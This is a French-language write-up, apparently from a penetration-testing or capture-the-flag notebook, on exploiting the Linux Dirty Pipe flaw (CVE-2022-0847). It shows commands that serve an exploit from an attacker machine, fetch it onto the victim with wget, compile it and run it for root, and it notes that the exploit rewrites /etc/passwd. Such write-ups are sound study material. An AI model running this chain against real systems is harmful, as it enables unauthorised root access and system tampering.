---
icon: linux
---

# DirtyPipe

{% hint style="info" %}
La vulnérabilité **Dirty Pipe** (CVE-2022-0847) est un bug découvert dans le noyau Linux, qui permet à un utilisateur local non privilégié de modifier des fichiers système en cours d'exécution, y compris des fichiers protégés comme **/etc/passwd**. Cette vulnérabilité exploite un défaut dans la gestion des tuyaux (pipes) dans le noyau, ce qui permet à un processus de modifier un fichier tout en étant utilisé par un autre processus, y compris des fichiers en lecture seule ou en écriture par des utilisateurs privilégiés.
{% endhint %}

## Exploitation Dirty Pipe

{% embed url="https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit" %}

Nous avons vérifié si la machine était vulnérable à l'exploitation DirtyPipe, un bug qui permet de modifier les fichiers système en cours d'exécution. Nous avons trouvé que la machine disposait de **gcc**, un compilateur C, disponible à l'emplacement `/usr/bin/gcc`.

```bash
which gcc
/usr/bin/gcc
```

Ensuite, nous avons utilisé **Python3** pour transférer l'exploit depuis notre machine locale vers la machine cible. Sur notre machine locale, nous avons lancé un serveur HTTP pour héberger l'exploit :

```bash
python3 -m http.server
```

Sur la machine victime, nous avons téléchargé l'exploit :

```bash
wget http://10.10.14.4/exploit.c
```

<figure><img src="../.gitbook/assets/image (1027).png" alt=""><figcaption></figcaption></figure>

Une fois l'exploit récupéré, nous avons compilé le fichier C avec **gcc** :

```bash
gcc exploit.c -o exploit
```

{% hint style="info" %}
L'exploit modifie le fichier `/etc/passwd` en injectant un hash de mot de passe, et ajoute un utilisateur `aaron` avec un mot de passe spécifique, le tout pour permettre une élévation de privilèges.
{% endhint %}

<figure><img src="../.gitbook/assets/{05D94990-84EC-461B-BE38-3349B04D7B5F}.png" alt=""><figcaption></figcaption></figure>

Finalement, il suffit d'exécuter le script :

```bash
./exploit
```

Cela nous permet d'obtenir un accès **`root`** à la machine

<figure><img src="../.gitbook/assets/image (1028).png" alt=""><figcaption></figcaption></figure>
